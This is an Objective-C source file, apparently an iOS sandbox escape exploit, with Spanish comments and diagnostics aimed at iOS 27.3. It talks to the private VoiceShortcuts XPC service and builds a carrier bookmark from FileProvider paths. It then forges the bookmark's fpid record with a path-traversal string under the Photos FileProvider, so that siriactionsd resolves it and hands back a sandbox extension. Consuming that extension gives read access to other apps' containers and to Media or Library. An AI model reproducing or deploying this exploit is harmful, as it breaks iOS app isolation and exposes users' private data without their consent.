//
//  blob_swap.m
//  blobswap
//
//  Created by ruter on 12.12.26.
//  Modified: multi-carrier + diagnostics for iOS 27.3
//

#include <dlfcn.h>
#include <stdio.h>
#include <sys/stat.h>
#include <unistd.h>
#include <libkern/OSByteOrder.h>

#import "blob_swap.h"
#import "bookmark.h"

static NSMutableString *g_log = nil;

static void bs_log(const char *fmt, ...) __attribute__((format(printf, 1, 2)));
static void bs_log(const char *fmt, ...) {
    va_list args;
    va_start(args, fmt);
    char *buf = NULL;
    vasprintf(&buf, fmt, args);
    va_end(args);
    if (!buf) return;
    printf("%s", buf);
    @synchronized ([NSNull null]) {
        if (!g_log) g_log = [NSMutableString new];
        [g_log appendFormat:@"%s", buf];
    }
    free(buf);
}

const char *bs_get_log(void) {
    @synchronized ([NSNull null]) {
        return g_log ? g_log.UTF8String : "";
    }
}

void bs_clear_log(void) {
    @synchronized ([NSNull null]) {
        g_log = [NSMutableString new];
    }
}

@class FPSandboxingURLWrapper;

@protocol bs_voice_shortcuts <NSObject>
- (void)resolveBookmarkData:(NSData *)data completion:(void (^)(FPSandboxingURLWrapper *, NSData *, NSError *))reply;
@end

static NSXPCConnection *g_conn;
static id<bs_voice_shortcuts> g_proxy;

static bool bs_connect(void) {
    if (g_proxy) {
        bs_log("(bs) reusing existing proxy\n");
        return true;
    }

    dlopen("/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts", RTLD_NOW);
    Protocol *protocol = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    if (!protocol) {
        bs_log("(bs) protocol unavailable\n");
        return false;
    }

    #pragma clang diagnostic push
    #pragma clang diagnostic ignored "-Warc-performSelector-leaks"
    g_conn = [[NSXPCConnection alloc] performSelector:NSSelectorFromString(@"initWithMachServiceName:options:") withObject:@"com.apple.siri.VoiceShortcuts.xpc" withObject:nil];
    #pragma clang diagnostic pop

    if (!g_conn) {
        bs_log("(bs) could not create xpc conn\n");
        return false;
    }

    g_conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:protocol];
    g_conn.invalidationHandler = ^{
        bs_log("(bs) xpc conn invalidated\n");
        g_proxy = nil;
        g_conn = nil;
    };

    g_conn.interruptionHandler = ^{
        bs_log("(bs) xpc conn interrupted\n");
        g_proxy = nil;
        g_conn = nil;
    };

    [g_conn resume];
    g_proxy = [g_conn remoteObjectProxyWithErrorHandler:^(NSError *e) {
        bs_log("(bs) xpc error: %s (%ld)\n", e.domain.UTF8String, (long)e.code);
    }];

    bs_log("(bs) connected to VoiceShortcuts\n");
    return true;
}

static uint32_t read32(NSData *d, NSUInteger off, BOOL *ok) {
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v; [d getBytes:&v range:NSMakeRange(off, 4)];

    return OSSwapLittleToHostInt32(v);
}

static uint32_t key_off(NSData *d, NSUInteger header, uint32_t wanted) {
    BOOL ok = true;
    uint32_t toc = read32(d, header, &ok);

    for (int chain = 0; toc && ok && chain < 8; chain++) {
        NSUInteger base = header + toc;
        uint32_t count = read32(d, base + 16, &ok);
        uint32_t next = read32(d, base + 12, &ok);
        if (!ok || count > 256) break;

        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = base + 20 + i * 12;
            uint32_t key = read32(d, e, &ok), off = read32(d, e + 4, &ok);

            if (!ok) break;
            if (key == wanted) return off;
        }

        toc = next;
    }

    return UINT32_MAX;
}

#pragma mark - XPC diagnostic ping

// Intenta resolver un bookmark simple para verificar que siriactionsd
// acepta resolveBookmarkData en esta versión de iOS. Retorna:
//  1 = resolve OK (wrapper returned)
//  0 = resolve failed (error or no wrapper)
// -1 = timeout (siriactionsd crashed / killed)
static int bs_xpc_ping(NSString *testPath) {
    if (!g_proxy) return -1;

    NSError *err;
    NSData *bm = [[NSURL fileURLWithPath:testPath]
        bookmarkDataWithOptions:0
        includingResourceValuesForKeys:nil
        relativeToURL:nil error:&err];
    if (!bm.length) {
        bs_log("(bs) DIAG: bookmark creation failed for %s: %s\n",
               testPath.UTF8String, err.localizedDescription.UTF8String);
        return 0;
    }

    __block int result = 0;
    dispatch_semaphore_t sema = dispatch_semaphore_create(0);
    [g_proxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *unused, NSError *e) {
        result = w ? 1 : 0;
        if (e) bs_log("(bs) DIAG resolve %s: %s (%ld)\n",
                       testPath.UTF8String, e.domain.UTF8String, (long)e.code);
        else if (w) bs_log("(bs) DIAG resolve %s: OK (wrapper)\n", testPath.UTF8String);
        else bs_log("(bs) DIAG resolve %s: nil wrapper, no error\n", testPath.UTF8String);
        dispatch_semaphore_signal(sema);
    }];

    if (dispatch_semaphore_wait(sema, dispatch_time(DISPATCH_TIME_NOW, 6 * NSEC_PER_SEC))) {
        bs_log("(bs) DIAG resolve %s: TIMEOUT (siriactionsd likely crashed)\n", testPath.UTF8String);
        return -1;
    }
    return result;
}

#pragma mark - Multi-path carrier

// Intenta bootstrappear un carrier (bookmark con fpid) probando múltiples rutas.
// Retorna el bookmark raw + el blob extraído, o nil si ninguna ruta funcionó.
static NSData *carrier(NSString **error, NSString **blob) {
    // Lista de rutas candidatas para el bootstrap y extracción de fpid.
    // El carrier necesita una ruta manejada por un FileProvider para que el
    // bookmark tenga record fpid (key 0x2070). CloudDocs es la opción principal
    // pero si iCloud no está activo, hay que probar alternativas.
    typedef struct {
        NSString *bootstrapParent;  // dir padre para obtener scope
        NSString *fpidPath;         // dir gestionado por FileProvider
        const char *label;
    } CarrierCandidate;

    CarrierCandidate candidates[] = {
        {
            @"/private/var/mobile/Library/Mobile Documents",
            @"/private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs",
            "iCloud-CloudDocs"
        },
        {
            @"/private/var/mobile/Library/Mobile Documents",
            @"/private/var/mobile/Library/Mobile Documents",
            "iCloud-MobileDocs"
        },
        {
            @"/private/var/mobile/Media",
            @"/private/var/mobile/Media/PhotoData",
            "Media-PhotoData"
        },
        {
            @"/private/var/mobile/Media",
            @"/private/var/mobile/Media/DCIM",
            "Media-DCIM"
        },
        {
            @"/private/var/mobile/Library",
            @"/private/var/mobile/Library/Photos",
            "Library-Photos"
        },
    };
    int nCandidates = sizeof(candidates) / sizeof(candidates[0]);

    // ── DIAGNÓSTICO: probar si resolveBookmarkData funciona en absoluto ──
    // Resolvemos un bookmark del propio contenedor de la app. Si esto falla
    // con timeout (4097), el XPC está muerto para TODO, no sólo Mobile Documents.
    bs_log("(bs) === DIAGNÓSTICO XPC ===\n");

    // Reconectar fresh para el diagnóstico
    if (!g_proxy) {
        bs_log("(bs) DIAG: proxy lost, reconnecting\n");
        if (!bs_connect()) {
            if (error) *error = @"reconnect failed for diagnostics";
            return nil;
        }
    }

    NSString *ownContainer = NSHomeDirectory();
    int pingOwn = bs_xpc_ping(ownContainer);
    bs_log("(bs) DIAG own container (%s): %s\n",
           ownContainer.UTF8String,
           pingOwn == 1 ? "OK" : pingOwn == 0 ? "FAIL (no wrapper)" : "TIMEOUT/CRASH");

    if (pingOwn == -1) {
        // siriactionsd crashed on our OWN container bookmark. Reconnect and try /tmp.
        bs_log("(bs) DIAG: siriactionsd crashed on own container, reconnecting for /tmp test\n");
        g_proxy = nil; g_conn = nil;
        if (!bs_connect()) {
            if (error) *error = @"siriactionsd crashes on resolveBookmarkData — XPC dead";
            return nil;
        }

        int pingTmp = bs_xpc_ping(@"/tmp");
        bs_log("(bs) DIAG /tmp: %s\n",
               pingTmp == 1 ? "OK" : pingTmp == 0 ? "FAIL" : "TIMEOUT/CRASH");

        if (pingTmp == -1) {
            bs_log("(bs) *** siriactionsd crashes on ALL resolveBookmarkData — approach dead on this iOS ***\n");
            if (error) *error = @"siriactionsd rejects all resolveBookmarkData (patched?)";
            return nil;
        }
    }

    // ── Probar cada candidato ──
    bs_log("(bs) === PROBANDO %d CARRIERS ===\n", nCandidates);

    for (int ci = 0; ci < nCandidates; ci++) {
        CarrierCandidate *c = &candidates[ci];
        bs_log("(bs) [%d/%d] %s: bootstrap=%s fpid=%s\n",
               ci + 1, nCandidates, c->label,
               c->bootstrapParent.UTF8String, c->fpidPath.UTF8String);

        // Reconectar si el proxy murió en un intento anterior
        if (!g_proxy) {
            bs_log("(bs) [%s] proxy lost, reconnecting\n", c->label);
            if (!bs_connect()) {
                bs_log("(bs) [%s] reconnect failed, skipping\n", c->label);
                continue;
            }
        }

        // Paso 1: crear bookmark para el padre (bootstrap)
        NSError *bootstrap_err;
        NSData *bootstrap = [[NSURL fileURLWithPath:c->bootstrapParent]
            bookmarkDataWithOptions:0
            includingResourceValuesForKeys:nil
            relativeToURL:nil error:&bootstrap_err];
        if (!bootstrap.length) {
            bs_log("(bs) [%s] bootstrap bookmark failed: %s\n",
                   c->label, bootstrap_err.localizedDescription.UTF8String);
            continue;
        }

        // Paso 2: resolver el bootstrap a través de siriactionsd para obtener scope
        __block FPSandboxingURLWrapper *bootstrap_wrapper = nil;
        dispatch_semaphore_t bootstrap_sema = dispatch_semaphore_create(0);
        [g_proxy resolveBookmarkData:bootstrap completion:^(FPSandboxingURLWrapper *w, NSData *unused, NSError *e) {
            bootstrap_wrapper = w;
            if (e) bs_log("(bs) [%s] bootstrap resolve error: %s (%ld)\n",
                          c->label, e.domain.UTF8String, (long)e.code);
            dispatch_semaphore_signal(bootstrap_sema);
        }];

        if (dispatch_semaphore_wait(bootstrap_sema, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC))) {
            bs_log("(bs) [%s] bootstrap TIMEOUT (siriactionsd crashed?)\n", c->label);
            g_proxy = nil; g_conn = nil;
            continue;
        }

        if (!bootstrap_wrapper) {
            bs_log("(bs) [%s] bootstrap returned no wrapper\n", c->label);
            continue;
        }

        // Paso 3: consumir la sandbox extension del bootstrap
        id bootstrap_obj = bootstrap_wrapper;
        NSData *scope = [bootstrap_obj valueForKey:@"scope"];
        if (scope.length) {
            NSMutableData *token = [scope mutableCopy]; uint8_t nul = 0; [token appendBytes:&nul length:1];
            int64_t handle = sandbox_extension_consume(token.bytes);
            bs_log("(bs) [%s] consumed bootstrap scope (%lu bytes, handle: %lld)\n",
                   c->label, (unsigned long)scope.length, handle);
        } else {
            bs_log("(bs) [%s] bootstrap wrapper returned no scope\n", c->label);
        }

        // Paso 4: crear bookmark para la ruta con FileProvider (fpid)
        NSError *e;
        NSData *bookmark = [[NSURL fileURLWithPath:c->fpidPath]
            bookmarkDataWithOptions:0
            includingResourceValuesForKeys:nil
            relativeToURL:nil error:&e];

        if (!bookmark.length) {
            bs_log("(bs) [%s] fpid bookmark failed for %s: %s\n",
                   c->label, c->fpidPath.UTF8String, e.localizedDescription.UTF8String);
            continue;
        }

        // Paso 5: extraer el fpid (key 0x2070) del bookmark
        BOOL ok = true;
        uint32_t header = read32(bookmark, 12, &ok);
        uint32_t offset = key_off(bookmark, header, 0x2070);

        if (!ok || offset == UINT32_MAX) {
            bs_log("(bs) [%s] no fpid record (0x2070) in bookmark — not a FileProvider path\n", c->label);
            continue;
        }

        NSUInteger base = header + offset;
        uint32_t len = read32(bookmark, base, &ok);
        if (!ok || base + 8 + len > bookmark.length) {
            bs_log("(bs) [%s] invalid fpid record\n", c->label);
            continue;
        }

        NSString *id_str = [[NSString alloc] initWithBytes:(const uint8_t *)bookmark.bytes + base + 8 length:len encoding:NSUTF8StringEncoding];
        NSArray *parts = [id_str componentsSeparatedByString:@"/"];
        if (parts.count < 4) {
            bs_log("(bs) [%s] unexpected fpid: %s\n", c->label, id_str.UTF8String);
            continue;
        }

        if (blob) *blob = parts[1];
        bs_log("(bs) [%s] *** CARRIER READY! fpid=%s (%lu bytes, blob=%s) ***\n",
               c->label, id_str.UTF8String, (unsigned long)bookmark.length,
               [parts[1] UTF8String]);

        return bookmark;
    }

    bs_log("(bs) all carrier candidates exhausted\n");
    if (error) *error = @"no carrier found (all paths failed)";
    return nil;
}

bool bs_grant(const char *target_cstr) {
    NSString *target = target_cstr ? [NSString stringWithUTF8String:target_cstr] : nil;

    if (!bs_connect()) return false;
    if (!target.length) target = @"/private/var/mobile/Containers/Data/Application";

    NSString *media = @"/private/var/mobile/Media";
    NSString *library = @"/private/var/mobile/Library";
    NSString *containers = @"/private/var/mobile/Containers";
    NSString *relative;

    if ([target isEqualToString:media] || [target hasPrefix:[media stringByAppendingString:@"/"]]) {
        relative = [@"../../../../../Media" stringByAppendingString:target.length > media.length ? [target substringFromIndex:media.length] : @""];
    } else if ([target isEqualToString:library] || [target hasPrefix:[library stringByAppendingString:@"/"]]) {
        relative = [@"../../../../../Library" stringByAppendingString:target.length > library.length ? [target substringFromIndex:library.length] : @""];
    } else if ([target hasPrefix:[containers stringByAppendingString:@"/"]]) {
        relative = [@"../../../../" stringByAppendingString:[target substringFromIndex:containers.length + 1]];
    } else {
        bs_log("(bs) rejected target (outside Media/Library/Containers?)\n");
        return false;
    }

    int before = access(target.fileSystemRepresentation, R_OK);
    bs_log("(bs) target=%s\n     readable=%s\n     relative=%s\n", target.UTF8String, before == 0 ? "true" : "false", relative.UTF8String);

    NSString *carrierError;
    NSString *blobStr;
    NSData *valid_carrier = carrier(&carrierError, &blobStr);
    if (!valid_carrier) {
        bs_log("(bs) carrier failed: %s\n", carrierError.UTF8String);
        return false;
    }

    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/com.apple.mobileslideshow.PhotosFileProvider//%@", blobStr, relative];
    bs_log("(bs) forged fpid: %s\n", fpid.UTF8String);

    uint8_t *forged_bytes = NULL;
    size_t forged_len = 0;
    if (!bm_replace_fpid(valid_carrier.bytes, valid_carrier.length, fpid.UTF8String, &forged_bytes, &forged_len)) {
        bs_log("(bs) forge failed :(\n");
        return false;
    }

    NSData *forged = [NSData dataWithBytes:forged_bytes length:forged_len];
    free(forged_bytes);
    bs_log("(bs) forged bookmark size: %lu bytes\n", (unsigned long)forged.length);

    // Reconectar si el proxy murió durante carrier()
    if (!g_proxy) {
        bs_log("(bs) proxy lost after carrier, reconnecting\n");
        if (!bs_connect()) {
            bs_log("(bs) reconnect failed\n");
            return false;
        }
    }

    __block FPSandboxingURLWrapper *wrapper;
    __block NSError *reply_err;
    dispatch_semaphore_t sema = dispatch_semaphore_create(0);

    [g_proxy resolveBookmarkData:forged completion:^(FPSandboxingURLWrapper *w, NSData *unused, NSError *e) {
        wrapper = w;
        reply_err = e;
        dispatch_semaphore_signal(sema);
    }];

    if (dispatch_semaphore_wait(sema, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC))) {
        bs_log("(bs) resolve timed out\n");
        return false;
    }

    if (!wrapper) {
        bs_log("(bs) resolve returned no wrapper: %s\n", reply_err.localizedDescription.UTF8String);
        return false;
    }

    NSString *resolved;
    NSData *resolvedScope;

    id wrapper_obj = wrapper;
    @try {
        resolved = [[wrapper_obj valueForKey:@"url"] path];
        resolvedScope = [wrapper_obj valueForKey:@"scope"];
    }

    @catch (NSException *x) {
        bs_log("(bs) wrapper inspection failed: %s\n", x.reason.UTF8String);
        return false;
    }

    bs_log("(bs) wrapper:\n     url=%s\n     scope=%lu\n", (resolved ?: @"(nil)").UTF8String, (unsigned long)resolvedScope.length);
    if (resolvedScope.length) {
        NSMutableData *token = [resolvedScope mutableCopy];
        uint8_t nul = 0;
        [token appendBytes:&nul length:1];

        int64_t handle = sandbox_extension_consume(token.bytes);
        bs_log("(bs) consumed scope handle: %lld\n", handle);
    } else {
        bs_log("(bs) no scope returned\n");
    }

    int after = access(target.fileSystemRepresentation, R_OK);
    bs_log("(bs) target=%s\n     resolved=%s\n     readable=%s\n", target.UTF8String, (resolved ?: @"?").UTF8String, after == 0 ? "true" : "false");
    return after == 0;
}
